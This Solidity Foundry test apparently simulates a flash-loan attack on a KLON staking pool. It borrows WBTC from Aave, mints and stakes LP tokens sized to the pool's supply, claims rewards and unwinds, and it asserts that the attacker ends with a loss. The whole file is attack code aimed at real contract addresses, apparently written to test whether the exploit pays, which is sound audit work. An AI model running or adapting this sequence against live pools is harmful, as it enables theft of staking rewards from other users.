// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20F { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); function totalSupply() external view returns(uint256); }
interface IPairF is IERC20F { function getReserves() external view returns(uint112,uint112,uint32); function mint(address) external returns(uint); function burn(address) external returns(uint,uint); }
interface IPoolF { function stake(uint) external; function withdraw(uint) external; function getReward() external; function totalSupply() external view returns(uint); }
interface IRouterF { function swapExactTokensForTokens(uint,uint,address[] calldata,address,uint) external returns(uint[] memory); }
interface IAaveF { function flashLoanSimple(address,address,uint,bytes calldata,uint16) external; }
contract FlashAttack is Test {
    address constant POOL = 0xDE8fBa1447f7c29F31Bd4aa0b9b1b51Eb6348148;
    address constant LP = 0x1F3D61248EC81542889535595903078109707941;
    address constant KLON = 0xB97D5cF2864FB0D08b34a484FF48d5492B2324A0;
    address constant WBTC = 0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599;
    address constant KBTC = 0xE6C3502997f97F9BDe34CB165fBce191065E068f;
    address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant AAVE = 0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2;
    uint256 beforeWBTC;
    function test_flash_aave_wbtc_loss() public {
        deal(WBTC, address(this), 5_000_000); // 0.05 WBTC buffer
        beforeWBTC = IERC20F(WBTC).balanceOf(address(this));
        IERC20F(WBTC).approve(AAVE, type(uint256).max);
        uint256 g = gasleft();
        IAaveF(AAVE).flashLoanSimple(address(this), WBTC, 15_000_000, "", 0);
        uint256 gused = g - gasleft();
        uint256 afterWBTC = IERC20F(WBTC).balanceOf(address(this));
        emit log_named_uint("before_wbtc_sats", beforeWBTC);
        emit log_named_uint("after_wbtc_sats", afterWBTC);
        emit log_named_uint("net_loss_sats", beforeWBTC > afterWBTC ? beforeWBTC - afterWBTC : 0);
        emit log_named_uint("gas", gused);
        require(afterWBTC < beforeWBTC, "expected loss");
    }
    function executeOperation(address asset, uint256 amount, uint256 premium, address, bytes calldata) external returns (bool) {
        require(msg.sender == AAVE && asset == WBTC, "auth");
        IERC20F wbtc = IERC20F(WBTC); IERC20F kbtc = IERC20F(KBTC); IERC20F klon = IERC20F(KLON);
        IERC20F(WBTC).approve(ROUTER, type(uint256).max);
        IERC20F(KBTC).approve(ROUTER, type(uint256).max);
        IERC20F(KLON).approve(ROUTER, type(uint256).max);
        // buy KBTC with 6,800,000 sats WBTC
        address[] memory p = new address[](2); p[0]=WBTC; p[1]=KBTC;
        uint256[] memory outs = IRouterF(ROUTER).swapExactTokensForTokens(6_800_000, 0, p, address(this), block.timestamp);
        emit log_named_uint("kbtc_bought", kbtc.balanceOf(address(this)));
        // proportional mint of A=S LP
        uint256 A = IPoolF(POOL).totalSupply();
        IPairF pair = IPairF(LP);
        (uint112 r0,uint112 r1,) = pair.getReserves();
        uint256 ts = pair.totalSupply();
        uint256 wreq = (uint256(r0) * A + ts - 1) / ts;
        uint256 kreq = (uint256(r1) * A + ts - 1) / ts;
        wbtc.transfer(LP, wreq);
        kbtc.transfer(LP, kreq);
        uint256 liq = pair.mint(address(this));
        emit log_named_uint("lp_minted", liq);
        IERC20F(LP).approve(POOL, type(uint256).max);
        IPoolF(POOL).stake(liq);
        IPoolF(POOL).getReward();
        uint256 kg = klon.balanceOf(address(this));
        emit log_named_uint("klon_gain", kg);
        IPoolF(POOL).withdraw(liq);
        IERC20F(LP).transfer(LP, liq);
        (uint256 got0,uint256 got1) = pair.burn(address(this));
        emit log_named_uint("burned_wbtc", got0); emit log_named_uint("burned_kbtc", got1);
        // sell KLON -> WBTC
        address[] memory pk = new address[](2); pk[0]=KLON; pk[1]=WBTC;
        if (kg > 0) IRouterF(ROUTER).swapExactTokensForTokens(kg, 0, pk, address(this), block.timestamp);
        // sell all KBTC -> WBTC
        emit log_named_uint("kbtc_bal_before_sell", kbtc.balanceOf(address(this)));
        emit log_named_uint("wbtc_bal_before_kbtc_sell", wbtc.balanceOf(address(this)));
        uint256 kb = kbtc.balanceOf(address(this));
        address[] memory pb = new address[](2); pb[0]=KBTC; pb[1]=WBTC;
        if (kb > 0) { uint256[] memory ob = IRouterF(ROUTER).swapExactTokensForTokens(kb, 0, pb, address(this), block.timestamp); emit log_named_uint("kbtc_sell_out_wbtc", ob[1]); }
        emit log_named_uint("wbtc_bal_after_kbtc_sell", wbtc.balanceOf(address(this)));
        emit log_named_uint("wbtc_before_repay", wbtc.balanceOf(address(this)));
        emit log_named_uint("repay_due", amount + premium);
        wbtc.approve(AAVE, amount + premium);
        return true;
    }
}
